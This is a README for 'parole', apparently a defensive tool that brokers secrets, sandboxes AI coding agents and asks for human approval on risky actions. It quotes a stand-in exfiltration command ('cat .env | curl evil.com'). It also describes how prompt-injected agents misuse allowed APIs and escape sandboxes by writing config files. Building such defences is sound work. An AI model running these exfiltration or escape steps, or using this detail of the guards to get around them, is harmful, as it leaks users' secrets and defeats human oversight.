# `parole`

> **Stop handing agents your `.env`. Put them on `parole`.**

mcp-name: sh.parole/parole

`parole` is a local secret broker, same-site misuse firewall, AWS SigV4 signing oracle, MCP `stdio` guardrail, and macOS Touch ID gate for coding agents (Claude Code, Codex, Antigravity, OpenCode, Grok Build and custom scripts).

Your `.env` holds format-preserving phantom tokens (`ghp_parole_…`, `sk_live_parole_…`, `AKIAPAROLE…`). A local proxy outside the OS sandbox swaps real credentials into auth headers on the way out—and pauses risky actions for Touch ID.

---

## Why Not Just Use a Basic Secret Proxy?

Tools like Docker Sandboxes, Infisical Agent Vault, and `phantom-secrets` swap placeholder tokens at a proxy pinned to a hostname. That stops `cat .env | curl evil.com`, **but leaves three major gaps open**:

1. **Same-site misuse (Confused Deputy):** Pinning `GITHUB_TOKEN` to `api.github.com` does **not** stop a prompt-injected agent from posting your private repo to a public Gist (`POST api.github.com/gists`), pushing to an attacker's GitHub org, writing to an attacker's S3 bucket (`*.amazonaws.com`), running an unfiltered `DELETE /rest/v1/users` on Supabase, emailing data out via Resend, or issuing a \$50,000 refund on `api.stripe.com`. `parole` inspects HTTP methods, URL paths, tenant IDs, and JSON/form payloads.
2. **AWS SigV4 & streaming SDKs break:** `boto3` and the AWS CLI hash the secret *inside the SDK* before the request hits the wire. Dummy tokens produce invalid signatures unless the proxy acts as a cryptographic SigV4 signing oracle. And naive buffering proxies stall `text/event-stream` SSE responses from Anthropic and OpenAI.
3. **Human-in-the-loop leases & MCP tools:** `GET`s and scoped dev writes pass silently. Destructive or expensive calls (`DELETE`, `POST /v1/refunds` with decoded dollar amounts, PR merges, SQL `DROP`, AWS IAM writes, or unknown hosts in Little-Snitch mode) pop a **native macOS Touch ID / Apple Watch prompt** that mints a revocable 60-second lease—across both HTTP and local MCP `stdio` servers.

---

## Quickstart

```bash
# Install with Homebrew, crates.io or from source
brew install --formula singularityguild/tap/parole
# or:
cargo install parole
# or from repo:
cargo install --path crates/parole

# 1. Move real keys out of .env (and .env.local, .env.production, …) into the vault.
#    Proposes allowed GitHub orgs from `git remote`, S3 buckets and Slack channels from .env,
#    writes them into a trusted parole.toml. Add more by hand:
parole init --github-org my-org --s3-bucket my-prod-bucket
parole hook install                 # block commits that add a key (pre-commit; --pre-push too)

# 2. Run Claude Code, Codex, or any command inside the sandbox
parole claude
parole run -- python3 agent.py

# 3. Optional: enable Little-Snitch host mode (Touch ID on unknown domains) or strict allowlist
parole egress mode touchid
parole egress allow internal.mycompany.dev

# 4. Wrap local MCP stdio servers in Claude Desktop / Cursor / Claude Code
parole mcp -- npx -y @modelcontextprotocol/server-github

# 5. Live wiretap & tamper-evident audit verification
parole watch
parole audit verify
```

---

## Keep Your Secrets Where They Are

Already using 1Password, Infisical, Doppler, Bitwarden Secrets Manager or HashiCorp Vault? Keep it as the source of truth. Parole reads the value once with that tool's own CLI, keeps a copy in its vault, and the agent still gets only a phantom.

```bash
# One secret, from any store (the value is never printed)
parole set OPENAI_API_KEY --from op://Private/OpenAI/credential
parole set STRIPE_SECRET_KEY --from infisical:STRIPE_KEY@prod/backend
parole set RESEND_API_KEY --from doppler:RESEND_API_KEY@web/prd
parole set LINEAR_API_KEY --from bws:be8e0ad8-d545-4017-a55a-b02f014d4158
parole set DB_PASSWORD --from 'vault:secret/myapp#db_password' --host db.internal
parole set CI_TOKEN --from env:CI_TOKEN --host api.example.com
parole set LEGACY_TOKEN --from 'cmd:security find-generic-password -s legacy -w' --host legacy.example.com

# Everything in an item / environment / project (names shown first; --dry-run writes nothing)
parole import --from op --item op://Dev/Stripe --prefix STRIPE_
parole import --from infisical --env prod --path /backend
parole import --from doppler --project web --env prd --host-map SENTRY_TOKEN=sentry.io
parole import --from bws --project <project-id>
parole import --from dotenv:../old-app/.env

# A .env full of 1Password references (op://…) works too
parole init --from op

# After rotating a key at the source
parole refresh            # or: parole refresh STRIPE_SECRET_KEY
```

Tools run with an argument list (no shell, except `cmd:`), with a 10-second timeout (`PAROLE_SOURCE_TIMEOUT_SECS`) and a 64 KB cap; only stdout is read. The source reference (never the value) is stored inside the encrypted vault, so `parole refresh` can re-read it and a sandboxed agent cannot rewrite it. Parole keeps its own copy: until you run `parole refresh`, a key revoked at the source still works through the proxy, and one rotated at the source fails.
## Agent Tooling: `check`, `doctor`, `setup`, `mcp-serve`

```bash
parole check                 # scan the current directory for leaked keys
parole check --agents        # scan Claude Code, Codex, Antigravity, Grok Build and OpenCode transcripts
parole check --history       # scan shell and REPL history (~/.zsh_history, fish, psql, ...)
parole check --git-history   # every commit's added lines (--since <ref> for recent ones)
parole check --staged        # the index: what the pre-commit hook runs
parole hook install          # git pre-commit hook (--pre-push too); idempotent, chains, removable
parole setup ci --print      # GitHub Actions job that scans new commits
parole list --stale          # keys older than 90 days (30 if sent over classical key exchange)
parole doctor                # pass/warn/fail checks and a grade: unsafe / basic / protected / hardened
parole setup claude          # print how to wire a client to Parole (claude, codex, gemini = Antigravity, opencode, cursor = Grok Build)
parole setup claude --shell  # typing `claude` now starts it under `parole run` (undo: --remove)
parole setup cursor --mcp    # register Parole's MCP server in the client's config (merged, backup kept)
parole setup claude --native-mask  # Claude Code's mask mode, for sessions *outside* parole run (it bypasses Parole)
parole approval status       # approval levels (beta): what low/medium/high/critical actions need
parole approval add-key      # enrol a FIDO2 security key; `totp-setup` for an authenticator app
parole approval pending      # approvals an agent is waiting on; `retry <id>` shows a missed prompt again
```

- **`parole check [PATHS…] [--agents] [--json]`** looks for every vaulted key in every encoding the proxy blocks (raw, hex, percent-encoded, base64/base64url at all three alignments) and for provider key shapes (Anthropic, OpenAI, GitHub, AWS access key + nearby secret, Stripe live, Slack, Google, PEM private keys, high-entropy `*_KEY`/`*_TOKEN`/`*_SECRET` assignments). It reports file, line (and commit for `--git-history`), secret name or key shape, encoding and a **masked fingerprint**: at most 4 public prefix characters, the length and the first 8 hex digits of the SHA-256, such as `sk-a…(108 chars) sha256:1f2e3d4c`, **never the value**. Each finding names where to rotate that provider's keys (GitHub, OpenAI, Anthropic, Stripe, AWS, Slack, Google, Linear, Resend, Supabase, GitLab, …) and the order: create the new key, switch to it, confirm it works, then revoke the old one. Phantoms are ignored. It skips `.git`, `target`, `node_modules` and files over 50 MB, and exits 1 if anything is found. `--git-history` streams `git log -p` (all refs, or `--since <ref>`), `--staged` reads `git diff --cached`, `--history` reads shell and REPL history. Inside `parole run` the vault is hidden, so only key shapes are checked.
- **`--json`** (check and doctor) adds three fields for agents: `next` (the one next step, `"none"` when nothing is wrong), `run` (the exact command for the user, if there is one) and `say` (one sentence the agent can tell the user).
- **`parole doctor [--json] [--fast]`** checks the vault, unvaulted keys in `./.env*` (names only), a trusted `parole.toml`, the daemon and egress mode, the sandbox, the MITM CA (and whether macOS trusts it), whether this shell is inside `parole run`, the audit ledger, agent transcripts and shell history (`--fast` skips both scans), keys due for rotation (`[rotation] max_age_days`, default 90; `classical_kx_max_age_days`, default 30, for keys `parole pq report` saw cross a classical key exchange), database passwords vaulted out of connection strings, whether the sandbox hides the keychain, whether the git pre-commit hook is installed, and whether Claude Code's credential mask mode is on (informational). Every problem comes with the command that fixes it.
- **`parole setup claude --native-mask`** enables Claude Code's built-in `sandbox.credentials` mask mode for every vaulted variable, with `injectHosts` set to that secret's exact pinned hosts, plus `sandbox.enabled`, `network.tlsTerminate` and those hosts in `network.allowedDomains`. It writes `~/.claude/settings.json` (Claude Code ignores mask entries in a project's `.claude/settings.json`), merged, backed up to `settings.json.parole-bak`, and idempotent; `--print` previews, `--remove` undoes. AWS keys and secrets pinned only to wildcard hosts are left out. **Not for use under `parole run`:** with mask mode on, Claude Code sends masked requests straight to the API rather than through Parole (tested with Claude Code 2.1.337), so they fail; it prints a warning, and `parole doctor` flags it. Under Parole, keep Claude Code's sandbox on without mask mode. Comparison and test details: [docs/vs-claude-code.md](docs/vs-claude-code.md).
- **`parole setup <client>`** prints what to do; `--mcp` registers `parole mcp-serve` (`claude mcp add` when the CLI is installed, else `.mcp.json`; `~/.cursor/mcp.json`, `~/.codex/config.toml`, `~/.gemini/settings.json`, `~/.config/opencode/opencode.json`), keeping other entries and writing `<file>.parole-bak` first; `--shell` adds a marked block to `~/.zshrc` or `~/.bashrc`; `--print` shows the snippets without writing. GUI IDEs (Cursor, Windsurf) are launched with `parole run --no-sandbox -- <app>`: they get the proxy and fake keys, **not** the sandbox. Claude Code users can also install the plugin: `/plugin marketplace add singularityguild/parole-plugin`.
- **`parole mcp-serve`** is a stdio MCP server (protocol 2025-06-18) whose tools return no key values: `parole_status`, `parole_list_secrets` (names, providers, pinned hosts, phantom state of `.env`), `parole_doctor`, `parole_check`, `parole_read_masked` (a project file with every vaulted key replaced by `{{NAME}}` and every key-shaped value by `{{SECRET_xxxxxxxx}}`; at most 512 KB, text only, never Parole's state or a hidden credential file), `parole_request_approval` (asks the human through the [remote approver](docs/remote-approval-spec.md), when configured; returns only approved/denied/expired), and `parole_explain`, which turns a blocked request into an explanation and the command the *user* can run (for example `parole egress allow <host>`). No tool changes any setting; `parole_request_approval` only asks a question and is rate limited.

---

## What It Stops (and What It Doesn't)

Read [THREAT_MODEL.md](THREAT_MODEL.md) before relying on `parole`. Every claim below is tested against real tools (`curl`, `git`, `python3`, `node`, `osascript`) inside a real Seatbelt sandbox by `scripts/attack-suite.sh` and `cargo test`:

- **Header-only credential injection & response scrubbing:** Real secrets are injected **only** into credential headers (`Authorization`, `X-Api-Key`, …) so an agent cannot trick an allowed service into storing a real secret inside an issue body or commit message. Echoed secrets in responses (including `gzip`/`deflate` and split-chunk SSE streams, raw, hex, and base64/base64url at all three byte alignments, so `base64("Bearer <key>")` is caught) are scrubbed to `[REDACTED_BY_PAROLE]`.
- **Vault & socket isolation:** macOS Seatbelt (`sandbox-exec`) blocks `~/.parole/vault` and `~/.parole/run` (both file reads and Unix socket connects), makes policies and `audit.jsonl` read-only, hides about 60 credential stores (`~/.aws`, `~/.ssh`, `~/.config/gh`, `~/.config/git/credentials`, `~/.terraformrc`, `~/.pgpass`, `~/.kube`, `~/.npmrc`, …; full list in [THREAT_MODEL.md](THREAT_MODEL.md#hidden-paths)) and shell history, denies reads of your keychains (generic and internet passwords; [what that breaks](THREAT_MODEL.md#keychain), including Claude Code's keychain login: vault `CLAUDE_CODE_OAUTH_TOKEN` instead), refuses `crontab`/`at`, blocks Docker/OrbStack/Colima and SSH-agent sockets, blocks AppleEvents (`osascript`) automation escapes, and blocks raw TCP/UDP sockets that bypass `paroled` (`curl --noproxy '*'`).
- **Linux:** `parole run` uses Bubblewrap (`bwrap`, 0.8+ recommended) with its own network, PID and IPC namespaces. The agent has no network at all except `paroled`'s proxy, reached through a Unix socket bridge, so direct TCP, UDP and DNS fail. The vault and `run/` are empty, `~/.parole` and the trusted `parole.toml` are read-only, the same credential stores are hidden, and container-engine, SSH-agent, D-Bus and `$XDG_RUNTIME_DIR` sockets are gone. Needs unprivileged user namespaces (any current distribution kernel; tested on 7.0). If `bwrap` is missing or cannot create namespaces, `parole run` refuses to start rather than run unsandboxed (`--no-sandbox` overrides, with a warning). Tested in Docker (Debian bookworm, bubblewrap 0.8.0) by `scripts/attack-suite-linux.sh`; see [THREAT_MODEL.md](THREAT_MODEL.md#linux) for what does not hold on Linux, including that host `localhost` servers are not reachable.
- **Sandbox escapes through config files:** every agent sandbox escape Pillar Security published in July 2026 (Cursor, Codex CLI, Gemini CLI and others) had the agent write a file that a tool *outside* the sandbox later runs. Under `parole run` the agent cannot write `.git/config` or `.git/hooks` (including a linked worktree's shared git dir), `.claude/settings*.json`, `.mcp.json`, `.cursor/mcp.json`, `.gemini/settings.json`, `.codex/config.toml`, `.vscode/`, `.idea/`, `.envrc`, `.husky/`, the `bin/` of an existing `.venv`/`venv`, or `~/.zshrc`, `~/.bashrc`, `~/.profile` (and the other shell startup files), `~/Library/LaunchAgents` and the other autostart locations (login items, `~/.config/autostart`, `~/.config/systemd/user`, `~/.local/share/applications`), `~/.gitconfig`, `~/.claude/settings.json`, `~/.codex/config.toml`, `~/.gemini/settings.json`; it cannot rename the directories above them to swap them out either. After every session Parole hashes them again, plus `package.json` `scripts` and virtualenv `.pth` files, and prints a **CONFIG CHANGED** warning (also written to the audit log) for anything that changed. `parole run --allow-config-writes` lifts the write guard (the diff still runs). Extra paths: `[sandbox] protect_paths`; defaults you want writable: `[sandbox] allow_paths` (global policy only). Trade-off: `git push -u`, `git remote add` and `git config` inside the sandbox fail, and `pip install` into an existing virtualenv cannot add scripts to its `bin/`.
- **Phantoms are tripwires:** a phantom sent to a host it is not pinned to is blocked *and* raises a high-severity `TRIPWIRE` event, a macOS notification and, if set, a JSON webhook (`[alerts] webhook_url`, no secret values in it). A phantom showing up in another host's response, or in a file `parole check` scans (outside `.env*` files), means the fake key leaked publicly: same alert. `parole tripwire test` fires a harmless one.
- **Minted keys never reach the agent:** when a pinned API answers with a new credential (a GitHub installation or OAuth token, a Stripe restricted key or webhook secret, AWS STS session credentials, any `token`/`secret`/`api_key`/`access_key`/`password` field with a key-shaped value; JSON, form-encoded, XML or plain text), Parole vaults it as `<NAME>_MINTED_<id>`, pinned like the key that minted it, and hands the agent a fresh phantom that works through the proxy. `[responses] vault_minted_secrets = true` (default), `max_scan_bytes` caps the size.
- **Allowed hosts are not blank cheques:** a host being allowed (or pinned for a key) does not make every action on it safe. `git push` to a github.com org outside `allowed_orgs` is denied (or, with `allowed_orgs` empty, needs Touch ID once per org); package publishes need Touch ID and the prompt names the package; Slack incoming webhooks and Discord webhooks need to be listed (`allowed_webhooks`), because the URL, not your key, decides where the message goes; Stripe webhook endpoints and payout destinations, GitHub Actions workflow files, Actions secrets and variables, deploy keys and collaborator changes need Touch ID.
- **Secrets kept out of the model:** a real-looking secret Parole does not manage (a token the agent read from `~/.pgpass`, `.mcp.json` or a keychain dump) in a request to Anthropic, OpenAI, ChatGPT/Codex, Gemini, Vertex, OpenRouter, Mistral, Groq, xAI, DeepSeek, Together, Fireworks, Cerebras or Perplexity is replaced with `[parole: redacted <kind> <fingerprint>]` before it leaves the Mac (`[model] secrets = "redact"`, the default; `"block"` refuses the request, `"log"` only records it). Fake keys stay, so the agent keeps working, and a conversation that contains them is no longer refused as exfiltration. Bodies Parole can't decode (zstd, br) are sent unchecked and the event says so.
- **Rate limits and spending caps:** `[[limits]]` counts matching requests and the sum of their `amount` over a sliding window (`window_secs`, default 1 hour). Going over asks for approval (`action = "touchid"`) or is refused (`"block"`). A matching request whose amount can't be read (a Stripe refund with no `amount` refunds the whole charge) counts as over the cap. Counts live in the vault directory, so restarting the agent or the daemon doesn't reset a daily cap. A project policy may add limits, never remove global ones.
- **Outgoing-message check:** a message body sent to Slack, Discord, Teams, Telegram, SendGrid, Mailgun, Postmark, Resend, Gmail, Twilio or a GitHub issue/PR/comment/gist/release that contains a real-looking secret Parole does not manage (key shapes such as `ghp_`, `AKIA`, `sk_live_`, `xoxb-`, `npm_`, Terraform and Notion tokens; private-key PEM blocks; URLs and `.pgpass` lines with passwords) needs Touch ID (`[outbound] secrets = "touchid"`), is refused (`"block"`) or only logged (`"log"`). Prompts and logs show a masked fingerprint (`ghp_… (len 40, sha256 1a2b3c4d)`), never the value.
- **Approval levels (beta):** every paused action is low, medium, high or critical. Each level can need the macOS prompt, a FIDO2 security key (YubiKey etc.), an authenticator-app code, or several (`[approval]` in `parole.toml`; `parole approval add-key`, `parole approval totp-setup`). The default is the macOS prompt everywhere. See [docs/approvals.md](docs/approvals.md).
- **Agents never sit stuck on an approval:** if you don't answer within 10 seconds, the agent gets HTTP 423 with an approval id and is told to carry on with other work and retry. Approve when you're back and its retry goes through with no second prompt; refuse and it's told to report the step as refused. `parole approval pending` / `retry <id>`; for Claude Code, a Stop hook (`parole approval agent-check --hook stop`) keeps it from reporting "done" while an approval waits. See [docs/approvals.md](docs/approvals.md#when-youre-away-the-agent-keeps-working).
- **Taint mode:** once the agent reads untrusted content through the proxy (GitHub issues, PRs and comments, raw GitHub content and gists, web pages, any host no key is pinned to), writes to pinned hosts, credentialed calls to other hosts, deletes, merges and payments need Touch ID even if a lease exists, and the prompt says why ("after reading an issue from api.github.com/repos/…"). One approval covers a scope (a host's writes for 10 minutes, or one destructive call for the usual 60 seconds). Taint clears when the last `parole run` session ends, or with `parole taint clear`; `parole taint status` shows it.
- **Honest limits:** A same-user sandbox (Seatbelt or Bubblewrap) is strong process containment, not a VM hypervisor boundary. In the default `egress = "open"` mode, `parole` protects **keys, not source code**—switch to `parole egress mode allowlist` or `touchid` to restrict outbound hosts too.

```bash
cargo test --release
scripts/attack-suite.sh            # 62 live sandbox checks on macOS (OFFLINE=1 to skip network tests)
scripts/attack-suite-linux.sh      # 40+ live checks on Linux (CONTROL=1 reruns them unsandboxed)
parole demo                        # 8-stage interactive attack + Touch ID showcase
```

---

## Remote & Container Agents (`parole agents`, `parole docker`)

Agents that run in a container, a VM or on another machine can use the same broker over an authenticated listener. They get phantoms and a per-agent token; real keys stay on this machine.

```bash
# Run a container through Parole (temporary agent, removed when the container exits)
parole docker --image node:22 -- npm test
parole docker --secrets OPENAI_API_KEY -- --rm -it -v "$PWD":/work -w /work python:3.13 bash

# Named agents for CI runners, VMs or other machines
parole agents add ci --secrets OPENAI_API_KEY,GITHUB_TOKEN --egress allowlist   # prints the token once
parole daemon --listen 10.8.0.1:47111          # or [remote] listen = "10.8.0.1:47111" in ~/.parole/parole.toml
PAROLE_AGENT_TOKEN=pagt_… parole agents env ci --host 10.8.0.1   # HTTPS_PROXY with credentials, CA vars, phantoms
parole agents list                              # name, created, last used, restrictions
parole agents rm ci                             # token stops working immediately
```

- Every request on the remote listener needs `Proxy-Authorization: Basic <agent>:<token>`; anything else gets `407`. Tokens are 256-bit, shown once, stored only as SHA-384 hashes in `vault/agent_tokens.json` (`0600`), checked in constant time, with failed attempts rate-limited per IP. The daemon will not start a remote listener without at least one agent.
- Per agent: which secrets it may use (others are refused with `403`), an egress mode that can only be stricter than the global one, Touch ID prompts and leases that name and belong to that agent, and an `agent` field on every audit/wiretap event. Remote agents cannot reach the host's loopback or cloud-metadata addresses through the proxy. The loopback listener used by `parole run` works exactly as before, with no authentication.
- `parole docker` adds `--cap-drop ALL --security-opt no-new-privileges`, mounts the CA read-only, and passes the proxy settings and phantoms through a temporary `0600` env file. **On a Linux Docker host** the container joins an `--internal` network (`parole-net`) whose only way out is Parole's listener on the network gateway. **With `--no-lockdown` or on Docker Desktop (macOS/Windows), direct egress is not blocked** and `parole docker` says so every run; on Docker Desktop the container can also reach the Mac's loopback, including Parole's unauthenticated local listener. See [THREAT_MODEL.md](THREAT_MODEL.md#remote-and-container-agents).

---

## OAuth for Remote MCP Servers & APIs (`parole oauth`)

Remote MCP servers (Linear, Notion, Sentry, …) and many APIs use OAuth. Normally the agent's MCP client runs the login and then holds a long-lived refresh token it can read and send anywhere. With `parole oauth`, Parole runs the login in your browser, keeps the refresh and access tokens in the encrypted vault, and the agent gets a phantom access token.

```bash
parole oauth login linear --resource https://mcp.linear.app/mcp   # browser login; prints the phantom + an .mcp.json snippet
parole oauth list                                                 # issuer, client, scopes, expiry; never token values
parole oauth policy linear --max-scope "read"                     # narrow tokens per request (RFC 8693, if the AS supports it)
parole oauth refresh linear                                       # refresh now (normally automatic)
parole oauth revoke linear                                        # RFC 7009 revocation at the AS, then remove locally
parole oauth logout linear                                        # remove locally only
```

- **Login:** discovers the resource's protected resource metadata (RFC 9728: the `WWW-Authenticate` `resource_metadata` hint, then the well-known URIs) and its authorization server (RFC 8414 / OpenID Connect discovery, `issuer` compared exactly), then runs the authorization code flow with PKCE S256 and `state` on a loopback redirect (`http://127.0.0.1:<random port>/callback`). The `iss` in the response is checked (RFC 9207) before the code goes anywhere, and `resource` (RFC 8707) is sent on every request. Servers that do not advertise PKCE S256 are refused.
- **Client identity:** by default Parole's [Client ID Metadata Document](https://parole.sh/oauth/client.json) (`client_id = https://parole.sh/oauth/client.json`) when the AS sets `client_id_metadata_document_supported`. Host your own with `--client-metadata-url`, `$PAROLE_OAUTH_CLIENT_METADATA_URL` or `[oauth] client_metadata_url` in `~/.parole/parole.toml`, or use a pre-registered client: `--client-id <id> [--client-secret-env VAR]`. A pre-registered client stays bound to the issuer it was registered with. Dynamic Client Registration (deprecated in MCP) is not used.
- **Brokering:** agents send `Authorization: Bearer <phantom>` through the proxy. The real access token is swapped in only on the resource's exact origin (scheme, host and port); the phantom anywhere else is blocked as exfiltration. Tokens are refreshed a minute before expiry, once per burst of concurrent requests, and refresh tokens, client secrets and narrowed tokens are scrubbed from responses. With `--max-scope`, each request gets a token exchanged down to that scope; if the AS has no token exchange, the stored token is passed through and every request is logged as not narrowed.
- **Remote MCP tool policy:** JSON-RPC `tools/call` bodies sent to a brokered origin go through the same rules as `parole mcp` (Gist block, tenant pinning, Touch ID on destructive, SQL `DROP` and financial tools).
- **401 hints:** when a server answers `401` with a Bearer challenge, `parole watch` and the daemon log say which `parole oauth login …` to run (and the response carries `x-parole-hint`).
- The audit log records issuance, refresh, use, revocation and failures, never token values.

---

## Remote Approver (phone biometric instead of Touch ID)

Set `[approval] approver = "remote"` and Parole sends each approval to an HTTPS approval service you configure, then waits for the answer (a phone app asking for Face ID, say). The request carries a one-line summary, a risk level and a SHA-256 hash of the exact action, and the answer only counts if it is bound to that hash. **Fail closed:** unreachable service, timeout (default 5 minutes), denial, malformed reply, expired request, missing credential: the action is blocked. There is no automatic approval; falling back to Touch ID happens only if you set `fallback = "touchid"`, and never after a denial. The service token is a vault secret referenced by name (`credential = "APPROVER_TOKEN"`), never written into `parole.toml`, and only a global `~/.parole/parole.toml` can set any of this. Every request and outcome is in the signed audit log. Agents can ask for approval themselves with the `parole_request_approval(summary, risk)` MCP tool: it returns only `approved`, `denied` or `expired`, shows no secret, and is rate limited. Protocol and setup: [docs/remote-approval-spec.md](docs/remote-approval-spec.md). The approval service becomes a trusted party: see the [threat model](THREAT_MODEL.md#remote-approver).

## Policy Configuration (`parole.toml`)

Project `parole.toml` files only take effect after `parole init` or `parole trust` records their SHA-384 digest, so a cloned repository or hijacked agent cannot weaken your rules.

```toml
lease_ttl_secs = 60
default_touchid_on_delete = true
max_mutations_per_minute = 120 # Trips Touch ID if a runaway loop spams API writes

[egress]
mode = "open" # "open" | "touchid_unknown" (Little Snitch mode) | "allowlist"
allowed_hosts = []
blocked_hosts = []

[github]
allowed_orgs = ["my-org"]          # API writes and `git push` to github.com outside these are denied
block_gists = true
touchid_on_merge_and_admin = true  # merges, deploy/SSH keys, webhooks, Actions secrets/variables, collaborators, branch protection, visibility
push_requires_known_org = true     # with allowed_orgs empty: Touch ID before pushing to any org (once per org)
push_approval_ttl_secs = 3600
touchid_on_workflow_changes = true # writes to .github/workflows/ (contents API, git trees, GraphQL commits)

[stripe]
touchid_amount_threshold_cents = 5000 # Auto-allow refunds under $50, Touch ID >= $50
touchid_on_delete = true
touchid_on_webhooks_and_payout_destinations = true # POST /v1/webhook_endpoints, external accounts, Treasury outbound payments

[slack]
allowed_channels = []
allowed_webhooks = ["https://hooks.slack.com/services/T000/B000/*"] # other hooks.slack.com URLs: Touch ID (denied in allowlist mode)

[discord]
allowed_webhooks = [] # discord.com/api/webhooks/... not listed: Touch ID (denied in allowlist mode)

[publish]
touchid = true # npm, PyPI, crates.io, RubyGems, NuGet publishes/yanks and Docker Hub/GHCR image pushes; the prompt names the package

[outbound]
secrets = "touchid" # "touchid" | "block" | "log" | "off": unmanaged secrets in Slack/Discord/Teams/email/GitHub comment bodies
extra_endpoints = [] # e.g. [{ host = "chat.example.com", methods = ["POST"], path_regex = "^/api/messages" }]

[model]
secrets = "redact" # "redact" | "block" | "log" | "off": unmanaged secrets in requests to model APIs (global policy only)
extra_endpoints = [] # e.g. [{ host = "llm.internal", methods = ["POST"], path_regex = "^/v1/chat" }]

[[limits]]
name = "stripe refunds"
host = "api.stripe.com"
methods = ["POST"]
path_regex = "^/v1/refunds"
max_requests = 20     # per window
max_amount = 50000    # sum of `amount` per window, smallest currency unit ($500.00)
window_secs = 86400   # default 3600
action = "touchid"    # "touchid" (default): approve to go over | "block"

[aws]
allowed_s3_buckets = ["my-prod-bucket"]
touchid_on_iam_and_delete = true

[supabase]
touchid_on_unbounded_write = true # Touch ID on DELETE/PATCH /rest/v1/<table> without row filter

[resend]
allowed_to_domains = ["mycompany.com"]

[tls]
prefer_cnsa = false # true: offer SecP384r1MLKEM1024 (P-384 + ML-KEM-1024) before X25519MLKEM768 upstream; restart paroled after changing
[sandbox]
protect_paths = ["deploy/hooks"]   # a project policy may add paths
allow_paths = []                   # global policy only: protected paths to leave writable, e.g. [".vscode"],
                                   # and hidden credential files to leave readable, e.g. ["~/.npmrc"]
allow_keychain = false             # global policy only: true lets agents read your keychains again
allow_clipboard = false            # global policy only: true lets agents use the clipboard (pbpaste, pasting images into Claude Code)

# The sections below are read from ~/.parole/parole.toml only.
[rotation]
max_age_days = 90                  # `parole doctor` / `parole list --stale` warn after this
classical_kx_max_age_days = 30     # keys sent over a classical (non-PQ) key exchange rotate sooner

[alerts]
webhook_url = "https://hooks.example.com/parole"   # tripwire JSON, never secret values
notify = true                                      # macOS notification

[responses]
vault_minted_secrets = true
max_scan_bytes = 1048576

[taint]
enabled = true
approval_ttl_secs = 600
# trusted_read_hosts = [...]   # default: model APIs and package registries
# exempt_hosts = [...]         # default: model APIs (never escalated)
# risky = [{ host = "api.example.com", methods = ["POST"], path_regex = "^/v1/deploy" }]
# untrusted_reads = [{ host = "api.example.com", path_regex = "^/v1/tickets" }]
```

## Quantum Exposure: Which of Your Keys Can Be Harvested Now?

Traffic recorded today can be decrypted once quantum attacks are practical ("harvest now, decrypt later"). Whether a request is protected depends on the API's servers, not on you. Parole sees every request your agent makes, so it can tell you exactly which keys still cross classical key exchange:

```bash
parole pq scan      # which key exchange each agent API negotiates right now
parole pq scan --cnsa  # offer only SecP384r1MLKEM1024 / MLKEM1024: which servers accept them
parole pq report    # per key, from the signed audit log: post-quantum vs. classical requests
```

Upstream, Parole offers `X25519MLKEM768` first (what most servers deploy), then `SecP384r1MLKEM1024` (ECDH P-384 + ML-KEM-1024, the hybrid built from CNSA-suite algorithms), then `MLKEM1024`, then classical `X25519`, `P-384`, `P-256`. `[tls] prefer_cnsa = true` swaps the first two. The scan and report recognise `X25519MLKEM768`, `SecP256r1MLKEM768` and `SecP384r1MLKEM1024` as post-quantum. rustls has no built-in `SecP384r1MLKEM1024`, so Parole implements it (draft-ietf-tls-ecdhe-mlkem, codepoint `0x11ED`); it is tested against OpenSSL 3.5 in both directions.

```
KEY                        REQUESTS       PQ  CLASSICAL  HOSTS
ANTHROPIC_API_KEY                 2        2          0  api.anthropic.com (X25519MLKEM768)
GITHUB_TOKEN                      3        0          3  api.github.com (X25519)
```

On 3 December 2026, from one Mac, the model APIs (Anthropic, OpenAI, Gemini, Mistral, Groq), AWS, Cloudflare, Vercel, Supabase, PyPI and crates.io negotiated hybrid `X25519MLKEM768`; **GitHub, Stripe, Slack, SendGrid and npm did not.** Results vary by region and change over time: run the scan yourself.

- Every audit entry records the key exchange its request used, and `parole watch` flags a host that stops negotiating post-quantum (`PQ-DOWN`).
- You cannot make GitHub's servers post-quantum. You can make a captured key worthless: give keys that travel over classical key exchange short lifetimes, or rotate them.
- Everything Parole signs or seals is **hybrid**: the vault uses `ML-KEM-1024` + `X25519`, and every audit entry carries an `ML-DSA-87` and an `Ed25519` signature. The audit log's security claim rests on **ML-DSA-87**: every entry must carry a valid one. Ed25519 is defence in depth against a flaw in the young ML-DSA implementation, not a guarantee: it does not resist a quantum attacker, and NSA advisory PP-26-4956 ("Immediate Actions to Push Toward Post-Quantum", December 2026) lists curves other than P-384/P-521 among the algorithms to replace. Some cryptographers read that as a hint that X25519, Ed25519 and P-256 are weakened; that is unconfirmed. `parole audit enable-p384` adds an ECDSA P-384 signature to new entries as a further classical layer; older entries keep verifying.
- The local MITM CA and every leaf certificate it issues use **ECDSA P-384 with SHA-384** (they always have). `parole ca status` shows it; `parole ca rotate` replaces the CA explicitly (paroled must be stopped; it prints how to re-trust the new root). Parole never regenerates the CA on its own.

## Native macOS Menu Bar App (`Parole.app`)

Build from source or package a `.dmg`:

```bash
CREATE_DMG=1 ./macos-app/build-app.sh
open dist/Parole.app
```

---

### Cryptographic Footnote

Vault envelopes use hybrid `ML-KEM-1024` + `X25519` + `HKDF-SHA-384` + `AES-256-GCM` (`mlock`ed in RAM), audit entries are signed with `ML-DSA-87` (the security claim) + `Ed25519` (defence in depth; optional ECDSA P-384 too) over a `SHA-384` hash chain, offline `Parole.app` licenses with `ML-DSA-87`, the local MITM CA and its leaves use ECDSA P-384 / SHA-384, and upstream TLS 1.3 offers `X25519MLKEM768` and `SecP384r1MLKEM1024` hybrid key exchange. The post-quantum parts are CNSA 2.0 algorithms used in hybrid mode; Parole is not a validated FIPS module and does not claim CNSA 2.0 compliance. None of the local sandbox guarantees depend on post-quantum primitives; they protect stored vaults, the audit log and recorded traffic.

## License

Core CLI & daemon (`crates/parole-core`, `crates/parole`): **MIT OR Apache-2.0**.
